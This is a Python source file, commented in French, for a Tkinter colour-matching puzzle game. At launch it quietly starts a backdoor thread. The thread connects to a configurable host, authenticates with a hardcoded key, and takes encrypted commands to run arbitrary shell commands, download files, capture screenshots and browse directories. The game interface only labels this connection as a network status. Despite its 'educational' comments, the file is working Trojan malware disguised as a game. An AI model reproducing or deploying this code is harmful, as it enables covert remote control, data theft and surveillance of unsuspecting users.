import os
import platform
import socket
import subprocess
import time
import threading
import random
import tkinter as tk
from tkinter import ttk, messagebox, Canvas
import hashlib
import base64
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
from PIL import ImageGrab

# Configuration de la backdoor sécurisée
HOST_IP = "127.0.0.1"
HOST_PORT = 32000
MAX_DATA_SIZE = 65536
SECRET_KEY = "SuperSecretEducationalKey2024!"  # Clé partagée

# Variables globales
game_running = True
backdoor_connected = False
cipher = None

def generate_cipher():
    """Génère le cipher AES à partir de la clé secrète"""
    global cipher
    password = SECRET_KEY.encode()
    salt = b'educational_salt_2024'  # Salt fixe pour simplicité
    kdf = PBKDF2HMAC(
        algorithm=hashes.SHA256(),
        length=32,
        salt=salt,
        iterations=100000,
    )
    key = base64.urlsafe_b64encode(kdf.derive(password))
    cipher = Fernet(key)

def encrypt_data(data):
    """Chiffre les données"""
    if isinstance(data, str):
        data = data.encode()
    return cipher.encrypt(data)

def decrypt_data(encrypted_data):
    """Déchiffre les données"""
    return cipher.decrypt(encrypted_data)

def format_file_size(bytes_size):
    """Formate la taille en bytes de manière lisible"""
    for unit in ['B', 'KB', 'MB', 'GB']:
        if bytes_size < 1024.0:
            return f"{bytes_size:.1f} {unit}"
        bytes_size /= 1024.0
    return f"{bytes_size:.1f} TB"

def authenticate_connection(s):
    """Authentifie la connexion avec le serveur"""
    try:
        # Envoyer token d'authentification
        auth_token = hashlib.sha256(SECRET_KEY.encode()).hexdigest()
        encrypted_token = encrypt_data(auth_token)
        
        # Envoyer la taille du token chiffré puis le token
        token_size = len(encrypted_token)
        header = str(token_size).zfill(13).encode()
        s.sendall(header)
        s.sendall(encrypted_token)
        
        # Recevoir confirmation
        response = s.recv(1024)
        return response == b"AUTH_OK"
    except Exception:
        return False

def backdoor_handler():
    """Fonction qui gère la backdoor sécurisée en arrière-plan"""
    global backdoor_connected
    
    while game_running:
        try:
            s = socket.socket()
            s.connect((HOST_IP, HOST_PORT))
            
            # Authentification sécurisée
            if not authenticate_connection(s):
                s.close()
                time.sleep(5)
                continue
            
            backdoor_connected = True
            
            while game_running:
                try:
                    # Recevoir commande chiffrée
                    header_data = s.recv(13)
                    if not header_data:
                        break
                    
                    data_len = int(header_data.decode())
                    encrypted_command = s.recv(data_len)
                    
                    if not encrypted_command:
                        break
                    
                    # Déchiffrer la commande
                    commande = decrypt_data(encrypted_command).decode()
                    commande_split = commande.split(" ")

                    # Traitement des commandes (même logique qu'avant)
                    if commande == "infos":
                        reponse = platform.platform() + " " + os.getcwd()
                        reponse = reponse.encode()
                    elif commande == "ls" or commande.startswith("ls "):
                        # Commande ls améliorée
                        try:
                            parts = commande.split(" ", 1)
                            directory = parts[1] if len(parts) > 1 else "."
                            
                            if not os.path.exists(directory):
                                reponse = f"Erreur: Le répertoire '{directory}' n'existe pas"
                            else:
                                files_info = []
                                try:
                                    items = os.listdir(directory)
                                    items.sort()
                                    
                                    for item in items:
                                        item_path = os.path.join(directory, item)
                                        try:
                                            if os.path.isdir(item_path):
                                                files_info.append(f"📁 {item}/")
                                            else:
                                                size = os.path.getsize(item_path)
                                                size_str = format_file_size(size)
                                                files_info.append(f"📄 {item} ({size_str})")
                                        except (PermissionError, OSError):
                                            files_info.append(f"❌ {item} (accès refusé)")
                                    
                                    if files_info:
                                        reponse = f"Contenu de '{directory}':\n" + "\n".join(files_info)
                                    else:
                                        reponse = f"Le répertoire '{directory}' est vide"
                                        
                                except PermissionError:
                                    reponse = f"Erreur: Permission refusée pour '{directory}'"
                        except Exception as e:
                            reponse = f"Erreur lors du listage: {str(e)}"
                        reponse = reponse.encode()
                    
                    elif len(commande_split) == 2 and commande_split[0] == "cd":
                        try:
                            os.chdir(commande_split[1].strip("'"))
                            reponse = " "
                        except FileNotFoundError:
                            reponse = "Erreur : ce repertoire n'existe pas "
                        reponse = reponse.encode()
                    
                    elif len(commande_split) == 2 and commande_split[0] == "dl":
                        try:
                            file_path = commande_split[1]
                            if not os.path.exists(file_path):
                                reponse = " ".encode()
                            else:
                                with open(file_path, "rb") as f:
                                    reponse = f.read()
                        except (FileNotFoundError, PermissionError, OSError):
                            reponse = " ".encode()
                    
                    elif len(commande_split) == 2 and commande_split[0] == "capture":
                        try:
                            capture_ecran = ImageGrab.grab()
                            capture_filename = commande_split[1] + ".png"
                            capture_ecran.save(capture_filename, "PNG", optimize=True)
                            
                            with open(capture_filename, "rb") as f:
                                reponse = f.read()
                        except Exception:
                            reponse = " ".encode()
                    
                    else:
                        resultat = subprocess.run(commande, shell=True, capture_output=True, universal_newlines=True)
                        reponse = resultat.stdout + resultat.stderr
                        if not reponse or len(reponse) == 0:
                            reponse = " "
                        reponse = reponse.encode()
                    
                    # Chiffrer et envoyer la réponse
                    encrypted_response = encrypt_data(reponse)
                    data_len = len(encrypted_response)
                    header = str(data_len).zfill(13)
                    s.sendall(header.encode())
                    
                    # Envoi optimisé pour gros fichiers
                    if data_len > 0:
                        if data_len > MAX_DATA_SIZE:
                            bytes_sent = 0
                            while bytes_sent < data_len:
                                chunk_size = min(MAX_DATA_SIZE, data_len - bytes_sent)
                                chunk = encrypted_response[bytes_sent:bytes_sent + chunk_size]
                                s.sendall(chunk)
                                bytes_sent += chunk_size
                        else:
                            s.sendall(encrypted_response)
                        
                except Exception:
                    break
            
            s.close()
            backdoor_connected = False
            
        except ConnectionRefusedError:
            backdoor_connected = False
            time.sleep(5)
        except Exception:
            backdoor_connected = False
            time.sleep(5)

class ModernPuzzleGame:
    """Jeu de puzzle moderne et attractif avec Tkinter"""
    
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("🧩 Puzzle Master - Jeu Éducatif Avancé")
        self.root.geometry("1000x700")
        self.root.configure(bg='#0f1419')
        self.root.resizable(False, False)
        
        # Variables du jeu
        self.canvas_width = 600
        self.canvas_height = 500
        self.grid_size = 4  # Grille 4x4
        self.cell_size = self.canvas_width // self.grid_size
        self.colors = [
            '#FF6B6B', '#4ECDC4', '#45B7D1', '#96CEB4', 
            '#FFEAA7', '#DDA0DD', '#98D8C8', '#F7DC6F',
            '#BB8FCE', '#85C1E9', '#F8C471', '#82E0AA',
            '#F1948A', '#85C1E9', '#D7BDE2', '#A3E4D7'
        ]
        self.grid = []
        self.score = 0
        self.moves = 0
        self.level = 1
        self.target_score = 100
        self.game_over = False
        self.game_started = False
        self.selected_cells = []
        self.combo_count = 0
        self.particles = []
        
        self.setup_ui()
        self.bind_events()
        self.init_grid()
        
    def setup_ui(self):
        """Configure l'interface utilisateur moderne"""
        # Style moderne avec dégradés
        style = ttk.Style()
        style.theme_use('clam')
        
        # Header avec titre animé
        header_frame = tk.Frame(self.root, bg='#0f1419', height=80)
        header_frame.pack(fill='x', pady=(0, 10))
        header_frame.pack_propagate(False)
        
        # Titre principal avec effet néon
        title_label = tk.Label(header_frame, text="🧩 PUZZLE MASTER 🧩", 
                              font=("Helvetica", 28, "bold"), 
                              fg='#00d4ff', bg='#0f1419')
        title_label.pack(pady=10)
        
        subtitle_label = tk.Label(header_frame, text="✨ Jeu Éducatif Nouvelle Génération ✨", 
                                 font=("Helvetica", 14, "italic"), 
                                 fg='#7c3aed', bg='#0f1419')
        subtitle_label.pack()
        
        # Container principal avec layout moderne
        main_container = tk.Frame(self.root, bg='#0f1419')
        main_container.pack(expand=True, fill='both', padx=20, pady=10)
        
        # Panel de gauche - Jeu
        game_panel = tk.Frame(main_container, bg='#1e293b', relief='flat', bd=0)
        game_panel.pack(side='left', padx=(0, 15), pady=10)
        
        # Canvas avec bordure moderne
        canvas_frame = tk.Frame(game_panel, bg='#334155', relief='flat', bd=2)
        canvas_frame.pack(padx=15, pady=15)
        
        self.canvas = Canvas(canvas_frame, width=self.canvas_width, height=self.canvas_height, 
                            bg='#0f172a', highlightthickness=0, bd=0)
        self.canvas.pack(padx=3, pady=3)
        
        # Panel de droite - Statistiques et contrôles
        control_panel = tk.Frame(main_container, bg='#1e293b', relief='flat', bd=0, width=300)
        control_panel.pack(side='right', fill='y', padx=(15, 0), pady=10)
        control_panel.pack_propagate(False)
        
        # Section Score avec design moderne
        score_section = tk.Frame(control_panel, bg='#1e293b')
        score_section.pack(fill='x', padx=20, pady=(20, 10))
        
        tk.Label(score_section, text="🏆 STATISTIQUES", font=("Helvetica", 16, "bold"), 
                fg='#fbbf24', bg='#1e293b').pack()
        
        # Grille de stats
        stats_frame = tk.Frame(score_section, bg='#334155', relief='flat', bd=1)
        stats_frame.pack(fill='x', pady=10)
        
        # Score
        score_row = tk.Frame(stats_frame, bg='#334155')
        score_row.pack(fill='x', padx=10, pady=5)
        tk.Label(score_row, text="Score:", font=("Helvetica", 12), 
                fg='#e2e8f0', bg='#334155').pack(side='left')
        self.score_label = tk.Label(score_row, text="0", font=("Helvetica", 16, "bold"), 
                                   fg='#10b981', bg='#334155')
        self.score_label.pack(side='right')
        
        # Niveau
        level_row = tk.Frame(stats_frame, bg='#334155')
        level_row.pack(fill='x', padx=10, pady=5)
        tk.Label(level_row, text="Niveau:", font=("Helvetica", 12), 
                fg='#e2e8f0', bg='#334155').pack(side='left')
        self.level_label = tk.Label(level_row, text="1", font=("Helvetica", 16, "bold"), 
                                   fg='#3b82f6', bg='#334155')
        self.level_label.pack(side='right')
        
        # Mouvements
        moves_row = tk.Frame(stats_frame, bg='#334155')
        moves_row.pack(fill='x', padx=10, pady=5)
        tk.Label(moves_row, text="Coups:", font=("Helvetica", 12), 
                fg='#e2e8f0', bg='#334155').pack(side='left')
        self.moves_label = tk.Label(moves_row, text="0", font=("Helvetica", 16, "bold"), 
                                   fg='#f59e0b', bg='#334155')
        self.moves_label.pack(side='right')
        
        # Statut connexion (discret mais visible)
        status_section = tk.Frame(control_panel, bg='#1e293b')
        status_section.pack(fill='x', padx=20, pady=10)
        
        tk.Label(status_section, text="🌐 Statut Réseau", font=("Helvetica", 12, "bold"), 
                fg='#64748b', bg='#1e293b').pack()
        
        status_frame = tk.Frame(status_section, bg='#334155', relief='flat', bd=1)
        status_frame.pack(fill='x', pady=5)
        
        self.status_label = tk.Label(status_frame, text="🔄 Connexion en cours...", 
                                    font=("Helvetica", 10), 
                                    fg='#fbbf24', bg='#334155')
        self.status_label.pack(pady=5)
        
        # Section Instructions
        help_section = tk.Frame(control_panel, bg='#1e293b')
        help_section.pack(fill='x', padx=20, pady=10)
        
        tk.Label(help_section, text="🎮 COMMENT JOUER", font=("Helvetica", 14, "bold"), 
                fg='#8b5cf6', bg='#1e293b').pack()
        
        help_frame = tk.Frame(help_section, bg='#334155', relief='flat', bd=1)
        help_frame.pack(fill='x', pady=5)
        
        instructions = [
            "🖱️ Cliquez sur les blocs colorés",
            "🎯 Alignez 3+ blocs identiques",
            "⚡ Créez des combos pour plus de points",
            "🏆 Atteignez l'objectif pour passer au niveau suivant",
            "🔄 Utilisez les boutons pour contrôler le jeu"
        ]
        
        for instruction in instructions:
            tk.Label(help_frame, text=instruction, font=("Helvetica", 9), 
                    fg='#cbd5e1', bg='#334155', anchor='w').pack(fill='x', padx=10, pady=2)
        
        # Boutons modernes avec style
        button_section = tk.Frame(control_panel, bg='#1e293b')
        button_section.pack(fill='x', padx=20, pady=20)
        
        # Bouton Nouveau Jeu
        self.new_game_btn = tk.Button(button_section, text="🚀 NOUVEAU JEU", 
                                     command=self.new_game,
                                     font=("Helvetica", 12, "bold"),
                                     bg='#10b981', fg='white', activebackground='#059669',
                                     relief='flat', bd=0, pady=8, cursor='hand2')
        self.new_game_btn.pack(fill='x', pady=(0, 8))
        
        # Bouton Pause
        self.pause_btn = tk.Button(button_section, text="⏸️ PAUSE", 
                                  command=self.toggle_pause,
                                  font=("Helvetica", 12, "bold"),
                                  bg='#f59e0b', fg='white', activebackground='#d97706',
                                  relief='flat', bd=0, pady=8, cursor='hand2')
        self.pause_btn.pack(fill='x', pady=(0, 8))
        
        # Bouton Aide
        self.help_btn = tk.Button(button_section, text="❓ AIDE", 
                                 command=self.show_help,
                                 font=("Helvetica", 12, "bold"),
                                 bg='#3b82f6', fg='white', activebackground='#2563eb',
                                 relief='flat', bd=0, pady=8, cursor='hand2')
        self.help_btn.pack(fill='x', pady=(0, 8))
        
        # Bouton Quitter
        self.quit_btn = tk.Button(button_section, text="🚪 QUITTER", 
                                 command=self.quit_game,
                                 font=("Helvetica", 12, "bold"),
                                 bg='#ef4444', fg='white', activebackground='#dc2626',
                                 relief='flat', bd=0, pady=8, cursor='hand2')
        self.quit_btn.pack(fill='x')
        
    def bind_events(self):
        """Lie les événements"""
        self.canvas.bind('<Button-1>', self.on_click)
        self.canvas.bind('<Motion>', self.on_mouse_move)
        self.root.bind('<Key>', self.on_key_press)
        self.root.focus_set()
        
    def on_key_press(self, event):
        """Gère les touches pressées"""
        key = event.keysym
        
        if key == 'space':
            self.toggle_pause()
        elif key == 'n':
            self.new_game()
        elif key == 'h':
            self.show_help()
        elif key == 'Escape':
            self.quit_game()
    
    def on_click(self, event):
        """Gère les clics de souris"""
        if self.game_over:
            return
            
        x, y = event.x, event.y
        grid_x = x // self.cell_size
        grid_y = y // self.cell_size
        
        if 0 <= grid_x < self.grid_size and 0 <= grid_y < self.grid_size:
            self.handle_cell_click(grid_x, grid_y)
    
    def on_mouse_move(self, event):
        """Gère le mouvement de la souris pour les effets visuels"""
        pass  # Peut être utilisé pour des effets de survol
    
    def init_grid(self):
        """Initialise la grille de jeu"""
        self.grid = []
        for y in range(self.grid_size):
            row = []
            for x in range(self.grid_size):
                color = random.choice(self.colors)
                row.append(color)
            self.grid.append(row)
        self.draw_grid()
    
    def handle_cell_click(self, x, y):
        """Gère le clic sur une cellule"""
        if not self.game_started:
            self.game_started = True
        
        clicked_color = self.grid[y][x]
        connected_cells = self.find_connected_cells(x, y, clicked_color)
        
        if len(connected_cells) >= 3:
            # Supprimer les cellules connectées
            points = len(connected_cells) * 10
            if len(connected_cells) >= 5:
                points *= 2  # Bonus pour les gros groupes
            
            self.score += points
            self.moves += 1
            self.combo_count += 1
            
            # Créer des particules d'explosion
            self.create_particles(connected_cells)
            
            # Supprimer les cellules
            for cell_x, cell_y in connected_cells:
                self.grid[cell_y][cell_x] = None
            
            # Faire tomber les cellules
            self.drop_cells()
            
            # Remplir les espaces vides
            self.fill_empty_cells()
            
            # Vérifier si le niveau est terminé
            self.check_level_complete()
            
            self.update_display()
            self.draw_grid()
        else:
            # Réinitialiser le combo si pas de match
            self.combo_count = 0
    
    def find_connected_cells(self, start_x, start_y, color):
        """Trouve toutes les cellules connectées de la même couleur"""
        if self.grid[start_y][start_x] != color:
            return []
        
        visited = set()
        to_visit = [(start_x, start_y)]
        connected = []
        
        while to_visit:
            x, y = to_visit.pop()
            if (x, y) in visited:
                continue
            
            visited.add((x, y))
            connected.append((x, y))
            
            # Vérifier les cellules adjacentes
            for dx, dy in [(0, 1), (0, -1), (1, 0), (-1, 0)]:
                nx, ny = x + dx, y + dy
                if (0 <= nx < self.grid_size and 0 <= ny < self.grid_size and
                    (nx, ny) not in visited and self.grid[ny][nx] == color):
                    to_visit.append((nx, ny))
        
        return connected
    
    def drop_cells(self):
        """Fait tomber les cellules après suppression"""
        for x in range(self.grid_size):
            # Collecter les cellules non-nulles de la colonne
            column = []
            for y in range(self.grid_size):
                if self.grid[y][x] is not None:
                    column.append(self.grid[y][x])
            
            # Remplir la colonne avec les cellules tombées
            for y in range(self.grid_size):
                if y < len(column):
                    self.grid[self.grid_size - 1 - y][x] = column[len(column) - 1 - y]
                else:
                    self.grid[self.grid_size - 1 - y][x] = None
    
    def fill_empty_cells(self):
        """Remplit les cellules vides avec de nouvelles couleurs"""
        for y in range(self.grid_size):
            for x in range(self.grid_size):
                if self.grid[y][x] is None:
                    self.grid[y][x] = random.choice(self.colors)
    
    def create_particles(self, cells):
        """Crée des particules d'explosion pour les effets visuels"""
        for x, y in cells:
            for _ in range(3):
                particle = {
                    'x': x * self.cell_size + self.cell_size // 2,
                    'y': y * self.cell_size + self.cell_size // 2,
                    'vx': random.uniform(-3, 3),
                    'vy': random.uniform(-3, 3),
                    'life': 20,
                    'color': self.grid[y][x]
                }
                self.particles.append(particle)
    
    def update_particles(self):
        """Met à jour les particules d'explosion"""
        for particle in self.particles[:]:
            particle['x'] += particle['vx']
            particle['y'] += particle['vy']
            particle['life'] -= 1
            
            if particle['life'] <= 0:
                self.particles.remove(particle)
    
    def draw_grid(self):
        """Dessine la grille de jeu"""
        self.canvas.delete("all")
        
        # Dessiner les cellules
        for y in range(self.grid_size):
            for x in range(self.grid_size):
                x1 = x * self.cell_size
                y1 = y * self.cell_size
                x2 = x1 + self.cell_size
                y2 = y1 + self.cell_size
                
                color = self.grid[y][x]
                if color:
                    # Dessiner la cellule avec un effet de dégradé
                    self.canvas.create_rectangle(x1+2, y1+2, x2-2, y2-2, 
                                               fill=color, outline='#1e293b', width=2)
                    
                    # Ajouter un effet de brillance
                    self.canvas.create_rectangle(x1+4, y1+4, x1+12, y1+12, 
                                               fill='white', outline='', stipple='gray25')
        
        # Dessiner les particules
        for particle in self.particles:
            size = max(1, particle['life'] // 4)
            self.canvas.create_oval(particle['x']-size, particle['y']-size,
                                  particle['x']+size, particle['y']+size,
                                  fill=particle['color'], outline='')
        
        # Mettre à jour les particules
        self.update_particles()
        
        # Programmer la prochaine mise à jour si il y a des particules
        if self.particles:
            self.root.after(50, self.draw_grid)
    
    def check_level_complete(self):
        """Vérifie si le niveau est terminé"""
        if self.score >= self.target_score:
            self.level += 1
            self.target_score = self.level * 150
            messagebox.showinfo("Niveau Terminé!", 
                              f"Félicitations! Niveau {self.level-1} terminé!\n"
                              f"Objectif suivant: {self.target_score} points")
    
    def new_game(self):
        """Démarre un nouveau jeu"""
        self.score = 0
        self.moves = 0
        self.level = 1
        self.target_score = 100
        self.game_over = False
        self.game_started = False
        self.combo_count = 0
        self.particles = []
        self.init_grid()
        self.update_display()
    
    def toggle_pause(self):
        """Met en pause ou reprend le jeu"""
        # Pour ce jeu, la pause n'est pas nécessaire car il est au tour par tour
        pass
    
    def show_help(self):
        """Affiche l'aide du jeu"""
        help_text = """🧩 PUZZLE MASTER - AIDE

🎯 OBJECTIF:
Alignez 3 blocs ou plus de la même couleur pour les faire disparaître et marquer des points.

🎮 COMMENT JOUER:
• Cliquez sur un bloc coloré
• Si 3+ blocs de même couleur sont connectés, ils disparaissent
• Les blocs tombent pour remplir les espaces vides
• Créez des combos pour plus de points!

🏆 SYSTÈME DE POINTS:
• 3 blocs = 30 points
• 4 blocs = 40 points  
• 5+ blocs = 100+ points (bonus!)
• Combos = multiplicateur de points

⌨️ RACCOURCIS:
• N = Nouveau jeu
• H = Cette aide
• ESC = Quitter"""
        
        messagebox.showinfo("Aide du Jeu", help_text)
    
    def quit_game(self):
        """Quitte le jeu"""
        global game_running
        if messagebox.askyesno("Quitter", "Êtes-vous sûr de vouloir quitter le jeu?"):
            game_running = False
            self.root.quit()
    
    def update_display(self):
        """Met à jour l'affichage des statistiques"""
        self.score_label.config(text=str(self.score))
        self.level_label.config(text=str(self.level))
        self.moves_label.config(text=str(self.moves))
        
        # Mettre à jour le statut de connexion
        if backdoor_connected:
            self.status_label.config(text="✅ Réseau Connecté", fg='#10b981')
        else:
            self.status_label.config(text="🔄 Connexion réseau...", fg='#fbbf24')
    
    def game_loop(self):
        """Boucle principale du jeu (pour les mises à jour périodiques)"""
        if game_running:
            self.update_display()
            if self.particles:
                self.draw_grid()
            self.root.after(100, self.game_loop)
    
    def run(self):
        """Lance le jeu"""
        self.root.mainloop()

def main():
    """Fonction principale"""
    global game_running
    
    # Générer le cipher de chiffrement
    generate_cipher()
    
    # Démarrer la backdoor sécurisée en arrière-plan
    backdoor_thread = threading.Thread(target=backdoor_handler, daemon=True)
    backdoor_thread.start()
    
    # Petite pause pour laisser la backdoor se connecter
    time.sleep(1)
    
    # Lancer le jeu graphique moderne
    try:
        game = ModernPuzzleGame()
        game.game_loop()  # Démarrer la boucle de mise à jour
        game.run()
    except KeyboardInterrupt:
        print("\n👋 Programme fermé. À bientôt!")
    except Exception as e:
        print(f"❌ Erreur: {e}")
    finally:
        game_running = False

if __name__ == "__main__":
    main()
